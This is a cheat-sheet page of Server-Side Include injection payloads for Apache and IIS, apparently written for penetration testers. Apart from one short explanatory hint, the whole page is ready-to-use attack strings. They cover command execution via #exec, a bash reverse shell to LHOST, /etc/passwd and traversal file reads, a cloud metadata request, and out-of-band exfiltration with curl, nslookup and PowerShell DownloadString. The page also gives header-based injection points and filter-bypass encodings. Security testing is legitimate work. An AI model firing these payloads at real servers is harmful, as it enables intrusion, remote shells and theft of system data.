---
title: "SSI Injection Cheat Sheet: File Inclusion and Command Execution"
description: >-
  Server-side include injection probes for command execution, file inclusion, environment disclosure, blind callbacks and input-filter testing.
icon: file-lines
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# SSI Injection

## SSI Injection — Apache Directives & Includes

{% hint style="info" %}
**What is SSI Injection?**

Server-Side Include injection occurs when input enters a document that the server processes for SSI directives. The directives resemble HTML comments but are evaluated before the response is delivered. File extension alone does not prove SSI is active; the handler, output filters, and Includes configuration control processing.
{% endhint %}

<details open>

<summary>Detection</summary>

{% code title="Apache/IIS" overflow="wrap" %}
```html
<!--#echo var="DATE_LOCAL" -->
```
{% endcode %}

{% code title="Apache" overflow="wrap" %}
```html
<!--#printenv -->
```
{% endcode %}

{% code title="Apache/IIS" overflow="wrap" %}
```html
<!--#echo var="DOCUMENT_NAME" -->
```
{% endcode %}

{% code title="Both" overflow="wrap" %}
```html
<!--#echo var="SERVER_SOFTWARE" -->
```
{% endcode %}

{% code title="Apache" overflow="wrap" %}
```html
<!--#config errmsg="SSI_ERR" --><!--#include virtual="/nonexistent" -->
```
{% endcode %}

{% code title="Apache" overflow="wrap" %}
```html
<!--#set var="x" value="1" --><!--#echo var="x" -->
```
{% endcode %}

{% code title="Indicator" overflow="wrap" %}
```text
[an error occurred while processing this directive]
```
{% endcode %}

{% code title="Apache" overflow="wrap" %}
```text
x<!--#echo var="HTTP_USER_AGENT" -->x
```
{% endcode %}

</details>

<details open>

<summary>Command Execution (#exec)</summary>

{% code title="Apache/Linux" overflow="wrap" %}
```html
<!--#exec cmd="id" -->
```
{% endcode %}

{% code title="Both" overflow="wrap" %}
```html
<!--#exec cmd="whoami" -->
```
{% endcode %}

{% code title="Linux" overflow="wrap" %}
```html
<!--#exec cmd="ls -la /" -->
```
{% endcode %}

{% code title="IIS/Windows" overflow="wrap" %}
```html
<!--#exec cmd="dir C:\\" -->
```
{% endcode %}

{% code title="Linux" overflow="wrap" %}
```html
<!--#exec cmd="cat /etc/passwd" -->
```
{% endcode %}

{% code title="Apache" overflow="wrap" %}
```html
<!--#exec cgi="/cgi-bin/script.sh" -->
```
{% endcode %}

{% code title="Linux" overflow="wrap" %}
```html
<!--#exec cmd="bash -i >& /dev/tcp/LHOST/4444 0>&1" -->
```
{% endcode %}

{% code title="Linux" overflow="wrap" %}
```html
<!--#exec cmd="id;uname -a;cat /etc/issue" -->
```
{% endcode %}

</details>

<details open>

<summary>File Read &amp; Include (#include)</summary>

{% code title="Apache" overflow="wrap" %}
```html
<!--#include virtual="/etc/passwd" -->
```
{% endcode %}

{% code title="Apache" overflow="wrap" %}
```html
<!--#include file="secret.txt" -->
```
{% endcode %}

{% code title="Linux" overflow="wrap" %}
```html
<!--#include file="../../../../etc/passwd" -->
```
{% endcode %}

{% code title="Apache" overflow="wrap" %}
```html
<!--#include virtual="/cgi-bin/printenv" -->
```
{% endcode %}

{% code title="Apache" overflow="wrap" %}
```html
<!--#include virtual="/server-status" -->
```
{% endcode %}

{% code title="Apache" overflow="wrap" %}
```html
<!--#include virtual="http://169.254.169.254/latest/meta-data/" -->
```
{% endcode %}

{% code title="Apache" overflow="wrap" %}
```text
<!--#fsize file="/etc/passwd" -->
```
{% endcode %}

{% code title="Apache" overflow="wrap" %}
```text
<!--#flastmod file="index.html" -->
```
{% endcode %}

</details>

<details open>

<summary>Environment &amp; Variable Disclosure</summary>

{% code title="Apache" overflow="wrap" %}
```html
<!--#echo var="DOCUMENT_ROOT" -->
```
{% endcode %}

{% code title="Apache" overflow="wrap" %}
```html
<!--#echo var="SCRIPT_FILENAME" -->
```
{% endcode %}

{% code title="Both" overflow="wrap" %}
```html
<!--#echo var="REMOTE_ADDR" -->
```
{% endcode %}

{% code title="Apache" overflow="wrap" %}
```html
<!--#echo var="QUERY_STRING_UNESCAPED" -->
```
{% endcode %}

{% code title="Apache" overflow="wrap" %}
```html
<!--#echo var="HTTP_COOKIE" -->
```
{% endcode %}

{% code title="Linux" overflow="wrap" %}
```html
<!--#exec cmd="env" -->
```
{% endcode %}

{% code title="IIS/Windows" overflow="wrap" %}
```html
<!--#exec cmd="set" -->
```
{% endcode %}

</details>

<details open>

<summary>Blind &amp; Out-of-Band</summary>

{% code title="Linux" overflow="wrap" %}
```html
<!--#exec cmd="sleep 10" -->
```
{% endcode %}

{% code title="Linux" overflow="wrap" %}
```html
<!--#exec cmd="ping -c 4 LHOST" -->
```
{% endcode %}

{% code title="Linux" overflow="wrap" %}
```html
<!--#exec cmd="nslookup `whoami`.OOB.example.com" -->
```
{% endcode %}

{% code title="Linux" overflow="wrap" %}
```html
<!--#exec cmd="curl http://OOB.example.com/$(id|base64)" -->
```
{% endcode %}

{% code title="Apache" overflow="wrap" %}
```html
<!--#include virtual="http://OOB.example.com/canary" -->
```
{% endcode %}

{% code title="IIS/Windows" overflow="wrap" %}
```html
<!--#exec cmd="powershell -c (New-Object Net.WebClient).DownloadString('http://OOB.example.com/c')" -->
```
{% endcode %}

</details>

<details open>

<summary>Injection Points &amp; Filter Bypass</summary>

{% code title="Stored" overflow="wrap" %}
```text
Hostname: <!--#exec cmd="id" -->
```
{% endcode %}

{% code title="Log-based" overflow="wrap" %}
```text
User-Agent: <!--#exec cmd="id" -->
```
{% endcode %}

{% code title="File upload" overflow="wrap" %}
```text
shell.shtml
```
{% endcode %}

{% code title="Bypass" overflow="wrap" %}
```text
<!--#\x65xec cmd="id" -->
```
{% endcode %}

{% code title="Bypass" overflow="wrap" %}
```text
<!--%23exec cmd="id" -->
```
{% endcode %}

{% code title="Bypass" overflow="wrap" %}
```html
<!--#exec	cmd="id"	-->
```
{% endcode %}

{% code title="ESI" overflow="wrap" %}
```text
<esi:include src="http://OOB.example.com/"/>
```
{% endcode %}

{% code title="ESI" overflow="wrap" %}
```text
<esi:include src="/" stylesheet="http://OOB.example.com/x.xsl"/>
```
{% endcode %}

</details>
